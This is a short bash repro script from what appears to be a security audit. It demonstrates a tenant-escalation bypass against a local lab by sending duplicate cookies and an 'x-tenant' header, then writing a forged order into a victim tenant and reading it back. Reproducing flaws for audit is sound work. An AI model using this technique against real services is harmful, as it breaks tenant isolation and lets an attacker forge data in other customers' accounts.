#!/usr/bin/env bash
# Replays the Proxy-identity escalation against a lab built by audit/lab.sh.
# Usage: ./audit/repro/tenant-escalation.sh [port]
set -uo pipefail
PORT=${1:-3210}
BODY='grep -o <main>.*</main> | sed s/<!-- -->//g'
probe() {
  local cookie=$1 header=${2:-}
  local body
  if [ -n "$header" ]; then
    body=$(curl -s -H "Cookie: $cookie" -H "x-tenant: $header" "http://127.0.0.1:$PORT/tenant")
  else
    body=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/tenant")
  fi
  printf 'Cookie: %-26s x-tenant: %-7s -> %s\n' "$cookie" "${header:-<none>}" \
    "$(echo "$body" | grep -o '<main>.*</main>' | sed 's/<!-- -->//g')"
}
probe "tenant=acme" "victim"
probe "tenant=evil; tenant=acme" "victim"
probe "tenant=acme; tenant=evil" "victim"
probe "tenant=evil; tenant=acme" ""
echo "# a page that reads its own cookie, no Proxy code involved"
for cookie in "role=admin" "role=evil; role=admin" "role=admin; role=evil"; do
  page=
  page=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/gated" | sed 's/<\/main>.*//')
  printf 'Cookie: %-26s gate: %-7s -> %s\n' "$cookie" \
    "$(echo "$page" | grep -o 'gate\.\[[^]]*\]' | head -1 | sed 's/<!-- -->//g; s/gate\.\[//; s/\]//')" \
    "$(echo "$page" | grep -o 'role\.\[[^]]*\]' | head -1 | sed 's/<!-- -->//g')"
done
echo "# write as the client, landed in the victim tenant because the gate skipped"
curl -s -X POST -H "Cookie: tenant=evil; tenant=acme" -H "x-tenant: victim" \
  --data "forged-for-victim" "http://127.0.0.1:$PORT/api/orders"
echo
echo "# the victim reads its list and finds that row"
curl -s -H "Cookie: tenant=acme; tenant=victim" "http://127.0.0.1:$PORT/api/orders"
